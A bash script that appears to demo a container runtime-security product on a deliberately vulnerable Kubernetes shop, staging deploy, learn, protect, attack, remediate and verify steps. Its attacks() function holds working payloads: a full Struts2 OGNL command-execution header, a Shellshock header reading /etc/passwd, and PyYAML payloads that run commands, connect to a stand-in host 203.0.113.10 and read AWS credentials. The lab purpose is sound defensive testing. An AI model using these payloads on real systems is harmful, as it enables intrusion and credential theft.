#!/usr/bin/env bash
# ACME Shop, end to end: a six-service shop with four known-vulnerable
# components goes from "deployed" to "remediated", and every step shows up
# in the hub's Remediation tab.
#
#   ./run.sh deploy      build-free: load images, deploy the shop, scan it
#   ./run.sh learn       customer traffic; profiles learn; CVEs found reachable
#   ./run.sh protect     decoy credentials, attack recorder, block mode
#   ./run.sh attack      four exploits through the storefront + credential theft
#   ./run.sh remediate   patched images rolled out (re-learn, then block again)
#   ./run.sh verify      the same attacks fail on the patched services
#   ./run.sh all         all of the above, in order
#   ./run.sh clean       delete the namespace
#
# Images: build them first with ./build.sh. Dashboard: make dashboard, then
# open the Remediation tab (filter: acme-shop).
set -uo pipefail
KUBE_CONTEXT="${KUBE_CONTEXT:-kind-shield-test}"
KIND_CLUSTER="${KIND_CLUSTER:-shield-test}"
LEARN_SECONDS="${LEARN_SECONDS:-180}"
DIR="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$DIR/../.." && pwd)"
NS=acme-shop
kubectl() { command kubectl --context "$KUBE_CONTEXT" "$@"; }
pass=0; fail=0
ok() { echo "   PASS: $1"; pass=$((pass+1)); }; bad() { echo "   FAIL: $1"; fail=$((fail+1)); }
say() { echo; echo "== $1"; }

PFS=""
cleanup() { for p in $PFS; do kill "$p" 2>/dev/null; done; }
trap cleanup EXIT
fwd() { # fwd <namespace> <target> <port> -> sets PORT
  PORT=$(( (RANDOM % 20000) + 20000 ))
  kubectl -n "$1" port-forward "$2" "$PORT:$3" >/dev/null 2>&1 & PFS="$PFS $!"
  for _ in $(seq 1 20); do curl -s -o /dev/null "http://127.0.0.1:$PORT/" && return; sleep 0.5; done
}
hub_up() { [[ -n "${HUB:-}" ]] && return; fwd shield-system svc/shield-hub 8080; HUB="http://127.0.0.1:$PORT"; }
shop_up() { [[ -n "${SHOP:-}" ]] && return; fwd "$NS" svc/storefront 8080; SHOP="http://127.0.0.1:$PORT"; }
api() { curl -sf -X POST -H 'Content-Type: application/json' -d "$2" "$HUB$1" >/dev/null; }

# issue_state <workload name> <cve> -> state in the Remediation view, or "none"
issue_state() {
  curl -s "$HUB/api/v1/remediation?namespace=$NS" | W="$1" C="$2" python3 -I -c '
import json, os, sys
for w in json.load(sys.stdin)["workloads"]:
    for i in w["issues"]:
        if w["workload"]["name"] == os.environ["W"] and i["cve"] == os.environ["C"]:
            print(i["state"]); sys.exit()
print("none")'
}
# wait_state <workload> <cve> <state> <seconds>
wait_state() {
  local s=""
  for _ in $(seq 1 $(( $4 / 5 ))); do s=$(issue_state "$1" "$2"); [[ "$s" == "$3" ]] && break; sleep 5; done
  [[ "$s" == "$3" ]] && ok "$1: $2 is $3" || bad "$1: $2 is ${s:-none}, want $3"
}
# violations <since> <workload-prefix> -> "action kind path by comm" lines
violations() {
  curl -s "$HUB/api/v1/violations" | S="$1" P="$2" python3 -I -c '
import json, os, sys
for v in json.load(sys.stdin):
    if v["namespace"] == "acme-shop" and v["time"][:19] >= os.environ["S"][:19] and v["pod"].startswith(os.environ["P"] + "-"):
        print(v["action"], v["kind"], v["path"], "by", v["comm"], "[" + v["mode"] + "]")' | sort | uniq -c
}
# started <app> -> when its container last started (restartCount rises only
# after the kubelet's back-off, the start time changes at once)
started() { kubectl -n "$NS" get pods -l app="$1" -o jsonpath='{range .items[*]}{.status.containerStatuses[0].state.running.startedAt}{"\n"}{end}' | head -1; }
crashed() { # crashed <app> <start time before> -> waits up to 60s for a new start
  for _ in $(seq 1 12); do s=$(started "$1"); [[ -n "$s" && "$s" != "$2" ]] && return 0; sleep 5; done; return 1
}
loadgen_ok() { # the last traffic round from the customer simulator
  kubectl -n "$NS" logs deploy/loadgen --tail=1 2>/dev/null
}

STRUTS_PAYLOAD() { # OGNL in Content-Type runs $1 with /bin/bash
  printf "%%{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='%s').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}" "$1"
}
show() { printf '   %-34s %s\n' "$1" "$(printf '%s' "$2" | tr '\n' ' ' | cut -c1-110)"; }

attacks() { # fire every exploit through the storefront, as an attacker on the internet would
  shop_up
  show "Struts RCE (catalog):" "$(curl -s --max-time 20 -H "Content-Type: $(STRUTS_PAYLOAD id)" "$SHOP/catalog/")"
  show "Shellshock (invoices):" "$(curl -s --max-time 20 -H 'User-Agent: () { :; }; echo; echo; /bin/cat /etc/passwd' "$SHOP/invoices")"
  show "PyYAML RCE (orders):" "$(curl -s --max-time 20 -X POST --data-binary '!!python/object/apply:subprocess.check_output [["id"]]' "$SHOP/orders/import")"
  show "PyYAML exfil to 203.0.113.10:" "$(curl -s --max-time 20 -X POST --data-binary '!!python/object/apply:socket.create_connection [["203.0.113.10", 443], 3]' "$SHOP/orders/import")"
  show "PyYAML steal AWS key (decoy):" "$(curl -s --max-time 20 -X POST --data-binary '!!python/object/apply:linecache.getline ["/root/.aws/credentials", 2]' "$SHOP/orders/import")"
  show "zlib heap overflow (media):" "$(python3 -I "$DIR/attack/zlib_payload.py" exploit | curl -s --max-time 20 -X POST --data-binary @- "$SHOP/media/")"
}

profile() { echo "deployment-$1"; }

stage_deploy() {
  say "deploy: load images into the cluster, deploy the shop, scan it"
  for i in acme-storefront:1 acme-orders:1 acme-orders:2 acme-invoices:2 acme-media:1 acme-media:2; do
    docker image inspect "shield-local/$i" >/dev/null 2>&1 || { echo "missing image shield-local/$i: run $DIR/build.sh"; exit 1; }
  done
  # LOAD_IMAGES: command that copies local images into the cluster's nodes
  # (default kind; GCP: deploy/terraform/gcp/load-images.sh).
  ${LOAD_IMAGES:-kind load docker-image --name "$KIND_CLUSTER"} shield-local/acme-storefront:1 shield-local/acme-orders:1 shield-local/acme-orders:2 \
    shield-local/acme-invoices:2 shield-local/acme-media:1 shield-local/acme-media:2 >/dev/null
  kubectl apply -f "$DIR/k8s/shop.yaml" >/dev/null
  for d in orders-db orders catalog invoices media storefront loadgen; do
    kubectl -n "$NS" rollout status deploy/"$d" --timeout=240s >/dev/null && ok "$d running" || bad "$d not running"
  done
  (cd "$ROOT" && make -s trivy KUBE_CONTEXT="$KUBE_CONTEXT" >/dev/null 2>&1) && ok "Trivy Operator scans $NS" || bad "Trivy upgrade"
}

stage_learn() {
  say "learn: ${LEARN_SECONDS}s of customer traffic; profiles learn, the scanner and the agents find what is reachable"
  hub_up
  echo "   loadgen: $(loadgen_ok)"
  sleep "$LEARN_SECONDS"
  kubectl -n "$NS" get bp -o custom-columns=PROFILE:.metadata.name,MODE:.spec.mode,PROGRAMS:.spec.learning.programs --no-headers | sed 's/^/   /'
  echo "   waiting for scans and reachability (up to 10 min)"
  wait_state orders CVE-2017-18342 reachable 600
  wait_state invoices CVE-2014-6271 reachable 300
  wait_state catalog CVE-2017-5638 reachable 300
  wait_state media CVE-2022-37434 reachable 120
}

stage_protect() {
  say "protect: decoy credentials on orders, attack recorder on the backends, block mode"
  hub_up
  api "/api/v1/profiles/$NS/$(profile orders)/decoys" '{"decoys":["/root/.aws/credentials"],"autoQuarantine":true}' && ok "orders: decoy /root/.aws/credentials, quarantine on open" || bad "decoys"
  for d in orders catalog invoices media; do api "/api/v1/profiles/$NS/$(profile $d)/capture" '{"capture":true}' || bad "capture $d"; done
  for d in storefront orders catalog invoices media; do
    api "/api/v1/profiles/$NS/$(profile $d)/mode" '{"mode":"block","force":true}' && ok "$d: block" || bad "$d: block"
  done
  sleep 20
  wait_state orders CVE-2017-18342 guarded 60
  wait_state catalog CVE-2017-5638 guarded 30
  last=$(loadgen_ok); echo "   loadgen after block: $last"
  [[ "$last" == "traffic [200, 200, 200, 200, 200, 200]" ]] && ok "customer traffic unaffected" || bad "customer traffic: $last"
}

stage_attack() {
  say "attack: exploits through the storefront"
  hub_up
  T0=$(date -u +%Y-%m-%dT%H:%M:%SZ)
  ORDERS_POD=$(kubectl -n "$NS" get pods -l app=orders -o jsonpath='{.items[0].metadata.name}')
  MEDIA_START=$(started media)
  attacks
  sleep 25   # agents flush every few seconds; the hub acts on the decoy
  echo "   kernel saw:"
  for d in catalog invoices orders media; do violations "$T0" "$d" | sed "s/^/     $d: /"; done
  [[ -n "$(violations "$T0" catalog | grep 'denied exec')" ]] && ok "catalog: Struts RCE refused" || bad "catalog: no denied exec"
  [[ -n "$(violations "$T0" invoices | grep 'denied exec')" ]] && ok "invoices: Shellshock refused" || bad "invoices: no denied exec"
  [[ -n "$(violations "$T0" orders | grep 'denied exec')" ]] && ok "orders: YAML RCE refused" || bad "orders: no denied exec"
  [[ -n "$(violations "$T0" orders | grep 'denied connect')" ]] && ok "orders: exfiltration connect refused" || bad "orders: no denied connect"
  [[ -n "$(violations "$T0" orders | grep 'decoy-opened')" ]] && ok "orders: decoy credentials opened -> alert" || bad "orders: no decoy alert"
  q=""; for _ in $(seq 1 12); do q=$(kubectl -n "$NS" get pod "$ORDERS_POD" -o jsonpath='{.metadata.labels.shield\.local/quarantine}' 2>/dev/null); [[ "$q" == true ]] && break; sleep 5; done
  [[ "$q" == true ]] && ok "orders pod $ORDERS_POD quarantined automatically" || bad "orders pod not quarantined"
  crashed media "$MEDIA_START" && ok "media crashed (memory corruption is not something block mode stops: patch it)" || bad "media did not crash"
  kubectl -n "$NS" rollout status deploy/orders --timeout=120s >/dev/null && ok "replacement orders pod serving" || bad "no replacement orders pod"
}

stage_remediate() {
  say "remediate: patched images (orders: PyYAML 5.4.1 + safe_load, invoices: Debian 12 bash, media: zlib 1.2.13)"
  hub_up
  echo "   catalog: no patched Struts build yet -> stays guarded in block mode (compensating control)"
  echo "   investigation: AttackRecords kept for the attacks:"
  kubectl -n "$NS" get attackrecords --no-headers 2>/dev/null | awk '{print "     " $1}' | head -6
  for q in $(kubectl -n "$NS" get pods -l shield.local/quarantine=true -o name); do
    kubectl -n "$NS" delete "$q" --wait=false >/dev/null && ok "deleted quarantined ${q#pod/} after investigation"
  done
  # A new version behaves differently (other programs, paths): re-learn it,
  # then block again.
  for d in orders invoices media; do api "/api/v1/profiles/$NS/$(profile $d)/mode" '{"mode":"learn"}' || bad "$d: learn"; done
  kubectl -n "$NS" set image deploy/orders app=shield-local/acme-orders:2 >/dev/null
  kubectl -n "$NS" set image deploy/invoices app=shield-local/acme-invoices:2 >/dev/null
  kubectl -n "$NS" set image deploy/media app=shield-local/acme-media:2 >/dev/null
  for d in orders invoices media; do kubectl -n "$NS" rollout status deploy/"$d" --timeout=180s >/dev/null && ok "$d rolled out" || bad "$d rollout"; done
  echo "   re-learning the new versions for 90s"
  sleep 90
  for d in orders invoices media; do api "/api/v1/profiles/$NS/$(profile $d)/mode" '{"mode":"block","force":true}' && ok "$d: block again" || bad "$d: block"; done
}

stage_verify() {
  say "verify: fixes confirmed by scans, the same attacks now fail"
  hub_up
  echo "   waiting for the new images to be scanned (up to 10 min)"
  wait_state orders CVE-2017-18342 fixed 600
  wait_state invoices CVE-2014-6271 fixed 300
  wait_state media CVE-2022-37434 fixed 120
  wait_state catalog CVE-2017-5638 guarded 30
  sleep 10
  T1=$(date -u +%Y-%m-%dT%H:%M:%SZ)
  MEDIA_START=$(started media)
  attacks
  sleep 20
  for d in catalog invoices orders media; do violations "$T1" "$d" | sed "s/^/     $d: /"; done
  [[ -n "$(violations "$T1" catalog | grep 'denied exec')" ]] && ok "catalog: still refused by the kernel" || bad "catalog: not refused"
  [[ -z "$(violations "$T1" invoices)" ]] && ok "invoices: Shellshock no longer runs anything" || bad "invoices: violations after the fix"
  [[ -z "$(violations "$T1" orders | grep -v decoy)" ]] && ok "orders: YAML no longer runs code" || bad "orders: violations after the fix"
  [[ "$(started media)" == "$MEDIA_START" ]] && ok "media: no crash" || bad "media crashed after the fix"
  last=$(loadgen_ok); echo "   loadgen: $last"
  [[ "$last" == "traffic [200, 200, 200, 200, 200, 200]" ]] && ok "customer traffic unaffected" || bad "customer traffic: $last"
}

case "${1:-}" in
  deploy) stage_deploy ;; learn) stage_learn ;; protect) stage_protect ;; attack) stage_attack ;;
  remediate) stage_remediate ;; verify) stage_verify ;;
  all) stage_deploy; stage_learn; stage_protect; stage_attack; stage_remediate; stage_verify ;;
  clean) kubectl delete ns "$NS" --wait=false; exit 0 ;;
  *) sed -n '2,17p' "$0"; exit 2 ;;
esac
echo; echo "SUMMARY: $pass passed, $fail failed"
[[ $fail -eq 0 ]]
